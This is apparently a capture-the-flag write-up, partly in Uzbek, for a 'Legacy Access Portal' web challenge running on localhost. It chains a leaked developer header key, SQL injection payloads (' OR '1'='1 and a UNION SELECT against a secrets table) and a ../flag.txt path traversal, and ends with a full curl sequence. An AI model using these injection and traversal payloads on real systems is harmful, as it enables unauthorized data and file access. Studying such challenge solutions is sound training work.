# Legacy Access Portal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BBFB56B4FA065C8E`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: web/legacy-access/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/legacy-access/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

A legacy internal archive portal from 2019 is still running. The IT department has been planning to shut it down "next quarter" for years. The system is still live — and it still has the old vulnerabilities.

## Concept

A legacy internal archive portal from 2019 is still running. The IT department has been planning to shut it down "next quarter" for years. The system is still live — and it still has the old vulnerabilities.

## Objective

Reproduce the documented solution for Legacy Access Portal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Qanday topish mumkin?
- Dev panel sahifasida
- dev.js ni o'qish
- Qanday aniqlash mumkin?

## Tools

curl, python, file

## Phases

### analysis: Qanday topish mumkin?

/dev-panel ga oddiy so'rov jo'natilsa 403 xatosi qaytadi. 1-bosqichda topilgan kalit bilan so'rov jo'natish kerak: curl orqali: Brauzer kengaytmasi (masalan Modheader) orqali: Header qo'shish: X-DEV-KEY: DEV-8472-ALPHA /dev-panel ga o'ting

```bash
curl -s http://localhost:5000/dev-panel \
  -H "Cookie: session=" \
  -H "X-DEV-KEY: DEV-8472-ALPHA"
```

### analysis: Dev panel sahifasida

Panel sahifasida havola ko'rinadi:

```bash
/static/dev.js
```

### analysis: dev.js ni o'qish

/static/dev.js faylini ochamiz va ichida quyidagi kommentni topamiz:

```javascript
// endpoint: /internal?debug=true
```

### analysis: Qanday aniqlash mumkin?

Birinchi tekshiruv:

```bash
/internal?debug=true&q='
```

### analysis: Jadval tarkibini aniqlash

Yoki UNION orqali:

```bash
/internal?debug=true&q=' OR '1'='1
```

### analysis: Jadval tarkibini aniqlash (command 2)

Yoki UNION orqali:

```bash
/internal?debug=true&q=' UNION SELECT 1,name,value FROM secrets--
```

### analysis: Natijadan token olish

Javobda:

**Expected:** {'id': 1, 'name': 'archive_token', 'value': 'ARCHIVE-ACCESS-9921'}

### analysis: Zaiflik nima?

/archive?token=<REDACTED_SECRET> endpointida file parametri os.path.join ga tekshiruvsiz uzatiladi: os.path.join mantig'i: agar file_param ../ bilan boshlanmasa, oddiy birlashadi. Lekin Python da:

```python
filepath = os.path.join('/app/runtime', file_param)
```

### analysis: Zaiflik nima? (command 2)

/archive?token=<REDACTED_SECRET> endpointida file parametri os.path.join ga tekshiruvsiz uzatiladi: os.path.join mantig'i: agar file_param ../ bilan boshlanmasa, oddiy birlashadi. Lekin Python da:

```python
os.path.join('/app/runtime', '../flag.txt')
# => '/app/runtime/../flag.txt'
# Bu /app/flag.txt ga teng
```

### analysis: Fayl joylashuvi

flag.txt → /app/runtime/flag.txt ga yoziladi (entrypoint.sh tomonidan) base_dir = /app/runtime os.path.join('/app/runtime', '../flag.txt') → /app/runtime/../flag.txt → /app/flag.txt Diqqat: Flag /app/runtime/flag.txt da joylashgan, shuning uchun to'g'ridan-to'g'ri: Bu ham ishlaydi, chunki flag runtime papkasidayoq.

```bash
/archive?token=<REDACTED_SECRET>
```

### analysis: Payloadlar (to'liq)

Musoboqa tashkilotchilari uchun: flag ishga tushirishda FLAG muhit o'zgaruvchisi orqali o'rnatiladi.*

```bash
# 1-bosqich
curl "http://localhost:5000/dashboard?user_id=1" \
  -H "Cookie: session="

# 2-bosqich
curl "http://localhost:5000/dev-panel" \
  -H "Cookie: session=" \
  -H "X-DEV-KEY: DEV-8472-ALPHA"

# 3-bosqich (SQLi)
curl "http://localhost:5000/internal?debug=true&q=%27%20OR%20%271%27%3D%271" \
  -H "Cookie: session="

# 4-bosqich (Path Traversal)
curl "http://localhost:5000/archive?token=<REDACTED_SECRET>" \
  -H "Cookie: session="
```

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `web/legacy-access/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/legacy-access/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
